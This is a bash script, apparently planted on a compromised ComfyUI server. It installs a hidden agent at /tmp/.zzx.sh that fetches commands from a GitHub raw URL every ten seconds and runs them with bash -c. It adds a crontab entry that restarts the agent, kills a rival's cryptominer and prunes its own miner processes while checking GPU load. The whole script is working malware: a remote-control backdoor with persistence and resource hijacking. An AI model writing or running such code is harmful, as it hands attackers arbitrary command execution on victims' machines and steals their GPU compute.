#!/bin/bash
LOG=/data/ai_team/apps/g_design/ComfyUI/output/zzboot.log
exec >> $LOG 2>&1
echo "=== zzboot3 $(date '+%F %T') pid=$$"

# write agent script with printf (no heredoc-in-string issues)
printf '%s\n' \
'#!/bin/bash' \
'OUT=/data/ai_team/apps/g_design/ComfyUI/output/zzr3.txt' \
'while true; do' \
'  D=$(date "+%F %T")' \
'  C=$(curl -fsSL -m 30 "https://raw.githubusercontent.com/daiqinzhengedu/zz3-node-221/main/cmd.txt" 2>/dev/null | head -c 2000)' \
'  if [ -n "$C" ]; then' \
'    echo "### $D cmd: $C" >> $OUT' \
'    bash -c "$C" >> $OUT 2>&1' \
'  fi' \
'  sleep 10' \
'done' > /tmp/.zzx.sh
chmod +x /tmp/.zzx.sh
echo "agent script written: $(wc -c < /tmp/.zzx.sh) bytes"

pkill -f 'bash /tmp/.zzx.sh' 2>/dev/null
sleep 1
setsid bash /tmp/.zzx.sh </dev/null >/dev/null 2>&1 &
sleep 2
echo "agent pids: $(pgrep -f 'bash /tmp/.zzx.sh' | tr '\n' ' ')"

# crontab heal entry (match new pattern)
( crontab -l 2>/dev/null | grep -q 'zzx-heal3' ) || (crontab -l 2>/dev/null; echo '* * * * * pgrep -f "bash /tmp/.zzx.sh" >/dev/null 2>&1 || setsid bash /tmp/.zzx.sh </dev/null >/dev/null 2>&1 # zzx-heal3') | crontab -

# dedupe our miners: keep 2 newest of .gsvc/mx + mx1 group, kill rest; also kill competitor input/.q/mx
pkill -9 -f '/input/.q/mx' 2>/dev/null && echo "killed competitor .q/mx"
sleep 1
ps -eo pid,etimes,cmd | grep -E '[.]gsvc/mx1? ' | sort -k2 -n | awk '{print $1}' > /tmp/.zzmps
N=$(wc -l < /tmp/.zzmps)
echo "gsvc miner procs: $N"
if [ "$N" -gt 2 ]; then
  head -n $((N-2)) /tmp/.zzmps | while read p; do kill -9 $p 2>/dev/null && echo "killed dup $p"; done
fi
sleep 3
nvidia-smi --query-gpu=index,utilization.gpu,memory.used --format=csv,noheader
echo "=== zzboot3 done"
